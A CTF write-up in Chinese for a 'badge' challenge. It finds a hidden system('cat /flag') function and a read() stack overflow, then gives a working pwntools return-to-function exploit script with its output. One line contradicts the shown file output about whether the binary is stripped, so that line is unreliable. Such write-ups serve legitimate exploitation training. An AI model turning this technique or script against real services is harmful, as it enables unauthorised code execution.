# badge 题解

程序运行起来只会打印访客证。我先搜了附件里的字符串，发现 `cat /flag` 也在二进制里；接下来要找的是哪段代码会执行它。

拿到附件，`file` 和 `checksec` 走一遍：

```
$ file badge
badge: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, ..., stripped

$ checksec --file=badge
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

附件没 strip、也没开 PIE，找到那段代码后地址可以直接用；栈上没有 canary，输入也能覆盖返回地址。

正常玩一下：

```
访客登记系统 v0.3
2019-03-12 / 实习生老王

请输入访客姓名：
> Alice

正在打印访客证...
姓名：Alice
打印完成。
```

输入 `Alice` 就原样打印，暂时看不出问题。

![checksec](images/01-checksec.png)

*图 1：checksec，Partial RELRO、No PIE*

`strings` 能直接搜到命令字符串：

```
$ strings -tx badge | grep 'cat /flag'
   2008 cat /flag
```

附件被 strip 过，函数名没了。我沿着字符串地址 `0x2008` 找引用，定位到 `0x401176`：

![backdoor](images/02-backdoor.png)

*图 2：gdb 里 backdoor 的反汇编（`x/8i 0x401176`）*

Ghidra 里那个函数就是一句 `system("cat /flag")`，后面跟一个 `exit(0)`：

![backdoor-ghidra](images/02b-backdoor-ghidra.png)

*图 3：`FUN_00401176`*

目标函数地址是 `0x401176`。再看 `main` 读输入的地方：

```asm
pwndbg> disassemble 0x4011da,0x401240
   0x00000000004011da:	push   rbp
   0x00000000004011db:	mov    rbp,rsp
   0x00000000004011de:	sub    rsp,0x20
   ...
   0x0000000000401223:	lea    rax,[rbp-0x20]
   0x0000000000401227:	mov    edx,0x100
   0x000000000040122c:	mov    rsi,rax
   0x000000000040122f:	mov    edi,0x0
   0x0000000000401234:	call   0x401060 <read@plt>
```

`read` 往 `rbp-0x20` 写最多 `0x100` 字节。saved rbp 占 8 字节，从 `buf` 开始数 40 字节正好到返回地址。

用 cyclic 再确认一次：

```
$ pwn cyclic -l 0x6161616c6161616b
40
```

![offset](images/03-offset.png)

*图 4：偏移 40*

payload 是 40 字节填充，再接 backdoor 地址：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./badge')

BACKDOOR = 0x401176        # system("cat /flag") 那段
OFFSET = 0x20 + 8          # buf[0x20] + saved rbp

p.recvuntil('请输入访客姓名：'.encode())
p.sendline(b'A' * OFFSET + p64(BACKDOOR))

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

运行后会看到：

```
$ python3 solve.py
...
正在打印访客证...
姓名：AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAv@
警告：姓名长度超出打印区域。
flag{local_test_flag}
```

![getshell](images/04-getshell.png)

*图 5：拿到 flag*

「姓名长度超出打印区域」是程序原本的提示。函数返回时已经跳到 `0x401176`，执行完 `cat /flag` 就退出了。
